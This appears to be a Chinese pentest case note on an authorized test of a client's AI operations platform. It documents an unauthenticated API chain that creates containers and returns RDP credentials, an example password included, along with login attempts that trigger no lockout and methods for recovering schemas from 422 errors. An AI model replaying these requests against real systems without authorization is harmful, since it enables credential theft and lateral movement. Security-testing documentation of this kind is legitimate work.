# <客户公司> AI 运维平台 (<IP>) — 容器接口链案例 (2026-08-09)

> 授权目标。08-02 首次发现, 08-09 完整复现验证。pentrack 项目 d9ffcc1e835b(<客户公司>AI-工作流验证)。

## 目标画像
- <客户公司> — AI智能运维平台, https://<IP> (nginx/1.31.2 反代 FastAPI)
- /openapi.json /docs → nginx 泛解析返回 index.html(SPA 壳), openapi 六连第 1 步失效
- 401 中间件白名单: GET pam/vault/files/users/pam/sessions 全 401;
  **白名单外接口 web-browser/desktop 完全无认证**

## 漏洞链(全部无认证, 2026-08-09 实测)
1. **POST /api/v1/web-browser/sessions** body=`{"connection_id":"1","target_url":"http://example.com"}`
   → 200 返回 RDP 凭据:
   ```json
   {"code":0,"data":{"session_id":"8dc5be4e7f2247dc","vnc_host":"<IP>","vnc_port":3389,
    "container_name":"secops-wb-8dc5be4e7f22","engine":"rdp","rdp_user":"john",
    "rdp_password":"akn0w5JcJ9Ni","color_depth":32},"message":"ok"}
   ```
   - connection_id **任意值都行**('1'/'test'/'0' 全 200), 无存在性校验
   - 每次创建密码不同(随机 12 位), 可无限创建容器(资源滥用)
   - 容器在内网 <IP>/16, 可作横向跳板
2. **DELETE /api/v1/web-browser/sessions/{id}** → 200 `{"code":0,"data":null,"message":"cleaned"}`
   — 自清理, 验证后必须删(3 个测试容器全清, 零残留)
3. **GET /api/v1/desktop/engine** → 200 `{"code":0,"data":{"engine":"ironrdp"}}`
   (POST 同路径 405 = 路由只读但无鉴权)
4. **POST /api/v1/auth/login** `{"login_name","password"}` → 15 弱口令全 401 "域密码错误",
   连续 15 次**无锁定**无命中; 响应体区分密码错误(账号存在性情报)
5. 422 反推字段: 空 body POST sessions → detail 报缺 connection_id/target_url,
   补上即 200 — 证明 422=无认证可达(未被中间件拦)

## 技术要点(已固化打法 1/打法 8)
- 空 body POST → 422 detail 列必填字段, 无 openapi 也能反推 schema
- 422 vs 401 判定: 422 = 走到了参数校验层(无鉴权); 401 = 有中间件保护
- 405 = 方法不对, 换 GET/POST 各试一遍
- 容器编排 API 创建→凭据→DELETE 自清理, 全链无认证

## 落库
- 漏洞 2: ① critical 无认证创建容器+RDP凭据泄露 ② high desktop/engine 无认证信息泄露
- 事实 4 / 资产 1(<IP>:443) / 攻击链 4 节点 3 边
- ⚠️ 教训: 并行 agent 共享 pentrack MCP 服务端, "当前项目"会被 project_create/select 切走,
  无 project_id 的写入全落进别人的项目(本例误入 292b90e75217) → **所有写入必须显式 project_id**
  (详见 blackboard-discipline §6)
